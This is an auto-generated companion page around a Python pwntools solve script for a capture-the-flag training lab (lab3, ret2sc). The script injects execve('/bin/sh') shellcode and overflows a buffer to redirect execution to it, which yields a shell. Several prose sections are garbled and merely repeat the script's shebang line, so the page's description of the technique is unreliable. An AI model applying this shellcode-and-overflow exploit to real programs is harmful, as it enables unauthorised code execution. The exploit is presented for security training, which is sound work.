# lab3

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9949E6B6566E7C1B`
> Repository: bash-c/HITCON-Training-Writeup
> Original path: LAB/lab3/solve.py
> Source: https://github.com/bash-c/HITCON-Training-Writeup/blob/8a3e329d2f8a5ad1e0947a80bdde90d79e71d873/LAB/lab3/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*-

## Concept

!/usr/bin/env python -*- coding: utf-8 -*-

## Objective

Use the documented lab3 script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- lab3
- miscellaneous
- Python

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*-

**Expected:** The script's inputs and assumptions match the target.

### exploitation: lab3

Run the documented lab3 script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
__Auther__ = 'M4x'

from pwn import *
context(os = "linux", arch = "i386")

io = process("./ret2sc")

shellcode = asm(shellcraft.execve("/bin/sh"))
io.sendlineafter(":", shellcode)

payload = flat(cyclic(32), 0x804a060)
io.sendlineafter(":", payload)

io.interactive()
io.close()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `bash-c/HITCON-Training-Writeup`
- Path: `LAB/lab3/solve.py`
- Commit: `8a3e329d2f8a5ad1e0947a80bdde90d79e71d873`
- URL: https://github.com/bash-c/HITCON-Training-Writeup/blob/8a3e329d2f8a5ad1e0947a80bdde90d79e71d873/LAB/lab3/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
